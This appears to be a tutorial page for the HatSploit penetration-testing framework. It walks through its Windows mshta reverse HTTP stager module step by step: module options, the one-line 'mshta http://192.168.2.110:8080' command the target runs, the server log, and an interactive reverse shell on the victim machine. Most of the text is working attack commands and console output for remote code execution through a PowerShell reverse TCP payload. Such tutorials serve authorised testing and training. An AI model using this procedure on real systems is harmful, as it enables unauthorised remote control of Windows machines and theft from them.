HatSploit Framework one has the ability to exploit Windows through one-line command entered in the command prompt (`cmd.exe`). This is a very simple method to obtain reverse shell with Windows machine, HatSploit starts http server and hosts `*.hta` file on it, after this, all we need from target is to run `mshta http://<server>`. After this, HatSploit will sent target payload we specified in module (learn about payloads here - [[HatSploit Payloads]]).

## Practising

So, let's use `exploit/windows/stager/mshta_reverse_http` module to start server and host our `*.hta` file. Run `show options` command to see all possible options to fill in.

```
(hsf)> use exploit/windows/stager/mshta_reverse_http
[*] Using default payload windows/generic/powershell_reverse_tcp...
(hsf: exploit: Windows Mshta Reverse HTTP Stager)> show options
 
Module Options (exploit/windows/stager/mshta_reverse_http):
 
    Option     Value                                     Required    Description                      
    ------     -----                                     --------    -----------                      
    FOREVER    no                                        no          Start listener forever.          
    PAYLOAD    windows/generic/powershell_reverse_tcp    yes         Payload to use.                  
    SHOST      192.168.2.110                             yes         Host to start http server on.    
    SPORT      8080                                      yes         Port to start http server on.    
    SRVHOST    0.0.0.0                                   yes         Local host to listen on.         
    SRVPORT    8888                                      yes         Local port to listen on.         
 
 
Payload Options (windows/generic/powershell_reverse_tcp):
 
    Option    Value            Required    Description    
    ------    -----            --------    -----------    
    LHOST     192.168.2.110    yes         Local host.    
    LPORT     8888             yes         Local port.

(hsf: exploit: Windows Mshta Reverse HTTP Stager)>
```

Lucky, as you can see, we use `windows/generic/powershell_reverse_tcp` pre-configured by the module payload. This payload will sent Powershell payload, that will establish reverse tcp shell with our HatSploit and we will got the session.

Now we should just execute the `run` command to start our http server and wait for connections. For our module config, `mshta` command will looks like this - `mshta http://192.168.2.110:8080`

After this command executed, we will got the session.

```
(hsf: exploit: Windows Mshta Reverse HTTP Stager)> run
[*] Configuring windows/generic/powershell_reverse_tcp payload...
[*] Generating payload...
[*] Starting http server on port 8080...
[*] Serving payload on http server...
[*] Listening for connections...
[*] Listening on port 8888...
[+] Connection from 192.168.2.114!
[*] Sending payload stage...
[+] Payload sent successfully!
[*] Connecting to 192.168.2.114...
[*] Establishing connection...
[*] Listening on port 8888...
[*] Connecting to 192.168.2.114...
[*] Establishing connection...
[+] Session 0 opened!
```

Let's check that this works correct. I'll spawn interactive connection with session we obtained after payload executed.

```
(hsf: exploit: Windows Mshta Reverse HTTP Stager)> sessions -l
 
Opened Sessions (windows):
 
    ID    Type     Host             Port    
    --    ----     ----             ----    
    0     shell    192.168.2.114    8888    
 
(hsf: exploit: Windows Mshta Reverse HTTP Stager)> sessions -i windows 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

Microsoft Windows [Version 6.1.7601]
(c) Microsoft Corporation (Microsoft Corp.), 2009. All rights reserved.

C:\Users\FELIX>whoami
whoami
felix-pb\felix

C:\Users\FELIX>
```